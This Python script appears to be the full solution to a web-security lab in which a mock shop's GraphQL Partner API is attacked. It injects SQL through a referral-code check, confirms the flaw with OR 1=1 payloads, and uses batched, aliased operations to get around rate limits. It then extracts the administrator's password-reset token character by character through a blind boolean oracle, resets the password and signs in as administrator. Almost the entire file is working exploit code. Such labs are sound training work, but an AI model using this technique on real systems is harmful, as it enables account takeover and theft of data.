#!/usr/bin/env python3
"""GQL-VH-01: Referral code checks against the alias cap. Complete solution script.

Recovers the administrator's reset token through referralCodeValid on the Partner API. The code is
concatenated and the answer is true or false. Each operation may hold 3 checks and each key 5 such requests a
minute, but a request may carry a batch of 20 operations: 60 questions a request, so a 4-way search per
character reads the token in 3 requests.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


PARTNER_API = "/partners/graphql"


def partner_key(shop):
    """The sandbox partner key, from the shop's Partner Hub page."""
    m = re.search(r'id="partner-key">([^<]+)<', shop.request("GET", "/partners")[2])
    if not m:
        raise Failed("no sandbox partner key on the Partner Hub page")
    return m.group(1).strip()


def gql(shop, key, query, variables=None, extensions=None):
    """One Partner API operation, or a batch: a list of (query, variables) pairs. Returns (HTTP status, JSON)."""
    if isinstance(query, list):
        body = [{"query": q, "variables": v or {}} for q, v in query]
    else:
        body = {"query": query, "variables": variables or {}}
        if extensions:
            body["extensions"] = extensions
            if query is None:
                del body["query"]
    headers = {"Content-Type": "application/json"}
    if key:
        headers["X-Partner-Key"] = key
    status, _, text = shop.request("POST", PARTNER_API, json.dumps(body), headers)
    try:
        return status, json.loads(text)
    except ValueError:
        raise Failed(f"HTTP {status}: {text[:200]}") from None


def errors(answer):
    """The error messages of one answer, joined."""
    return " | ".join(e.get("message", "") for e in (answer or {}).get("errors") or []) if isinstance(answer, dict) else ""


def data(answer, *path):
    """answer["data"][path…], or None."""
    value = answer.get("data") if isinstance(answer, dict) else None
    for step in path:
        if value is None:
            return None
        value = value[step] if isinstance(step, int) else value.get(step)
    return value


CHECK = "query($c: String!) { referralCodeValid(code: $c) }"
TOKEN = "(SELECT token FROM password_resets WHERE user_id=1)"


def splits(n):
    """Where to cut n candidates into at most 4 parts: answers to 'above the last of part k?' pick the part."""
    return list(range(1, n)) if n <= 4 else sorted({(n * k) // 4 for k in (1, 2, 3)})


def solve(shop, args):
    key = partner_key(shop)  # page: the Partner Hub
    # 1. One batch (one request): a valid code, an unknown one, and a condition that is true or false.
    status, answers = gql(shop, key, [(CHECK, {"c": "partner-portal"}), (CHECK, {"c": "no-such-code"}),
                                      (CHECK, {"c": "x' OR 1=1-- -"}), (CHECK, {"c": "x' OR 1=2-- -"})])
    if status != 200 or not isinstance(answers, list):
        raise Failed(f"HTTP {status}: {errors(answers)}")
    seen = [data(a, "referralCodeValid") for a in answers]
    print("valid, unknown, true, false:", seen, file=sys.stderr)
    if seen != [True, False, True, False]:
        raise Failed("the referral code is not concatenated")
    # 2. 20 operations of 3 aliased checks: for each position, which quarter of the candidates holds it.
    candidates = {pos: list(TOKEN_ALPHABET) for pos in range(1, 21)}
    for _ in range(3):
        batch, plan = [], []
        for pos, cand in candidates.items():
            cuts = splits(len(cand)) or [1]
            names = [f"g{i}" for i in range(len(cuts))]
            query = ("query(" + ", ".join(f"${n}: String!" for n in names) + ") { "
                     + " ".join(f"{n}: referralCodeValid(code: ${n})" for n in names) + " }")
            batch.append((query, {n: f"x' OR ASCII(SUBSTRING({TOKEN},{pos},1))>{ord(cand[c - 1])}-- -"
                                  for n, c in zip(names, cuts)}))
            plan.append((pos, cuts, names))
        status, answers = gql(shop, key, batch)
        if status != 200 or not isinstance(answers, list):
            raise Failed(f"HTTP {status}: {errors(answers)}")
        for (pos, cuts, names), answer in zip(plan, answers):
            cand = candidates[pos]
            if len(cand) == 1:
                continue
            above = sum(1 for n in names if data(answer, n))
            bounds = [0] + cuts + [len(cand)]
            candidates[pos] = cand[bounds[above]:bounds[above + 1]]
        print("  " + "".join(c[0] if len(c) == 1 else "?" for c in candidates.values()), file=sys.stderr)
    token = "".join(c[0] for c in candidates.values())
    take_over(shop, token)  # page: the password reset form
    return f"reset token {token}; signed in as administrator"


if __name__ == "__main__":
    main(solve)
